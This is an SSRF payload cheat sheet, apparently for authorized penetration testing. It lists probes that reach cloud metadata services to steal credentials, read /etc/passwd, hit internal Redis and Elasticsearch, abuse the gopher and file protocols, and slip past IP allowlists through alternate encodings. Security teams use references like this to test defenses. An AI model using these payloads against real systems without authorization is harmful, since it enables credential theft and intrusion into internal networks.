# SSRF — Payload Reference

> Reference only. Log every payload to `payload-log.md` BEFORE sending.

## When to use
Any parameter that causes the server to make an outbound request
(URL fetch, webhook, image import, PDF render, XML parser).

## Detection probes
| Target | Probe |
|---|---|
| Loopback | `http://127.0.0.1/`, `http://localhost/` |
| Cloud metadata (AWS) | `http://169.254.169.254/latest/meta-data/` |
| Cloud metadata (GCP) | `http://metadata.google.internal/computeMetadata/v1/` (with `Metadata-Flavor: Google`) |
| Cloud metadata (Azure) | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (with `Metadata: true`) |
| File read | `file:///etc/passwd`, `file:///c:/windows/win.ini` |
| Internal services | `http://127.0.0.1:6379/` (Redis), `http://127.0.0.1:9200/` (Elasticsearch) |
| DNS | `http://<your-collaborator>/` |

## Sub-classes
- **Internal access** — reach services behind the firewall
- **Cloud metadata** — steal IAM credentials / instance tokens
- **Protocol abuse** — `file://`, `gopher://`, `dict://`, `ftp://`
- **IP bypass** — evade allowlist/denylist

## IP bypass tricks
| Trick | Example |
|---|---|
| Decimal | `http://2130706433/` (= 127.0.0.1) |
| Octal | `http://0177.0.0.1/` |
| Hex | `http://0x7f.0x0.0x0.0x1/` |
| Short | `http://127.1/` |
| IPv6 | `http://[::1]/` |
| DNS rebinding | controlled DNS → 127.0.0.1 |
| Redirect chain | `http://allowed/redirect?to=http://127.0.0.1/` |
| `@` trick | `http://allowed@127.0.0.1/` |
| Fragment | `http://127.0.0.1/#allowed.com` |

## Blind SSRF
- Use an out-of-band listener (Burp Collaborator, interactsh, your own VPS)
- Watch DNS + HTTP callbacks
- Check timing differences for internal reachability

## Testing checklist
- [ ] Outbound request confirmed (OOB callback)
- [ ] Protocol support mapped (http/https/file/gopher)
- [ ] Allowlist/denylist behavior noted
- [ ] Metadata endpoint reachable? (authorized targets only)
- [ ] Evidence saved

## References
- PayloadsAllTheThings — SSRF
- OWASP WSTG — WSTG-INPV-19
- PortSwigger SSRF labs
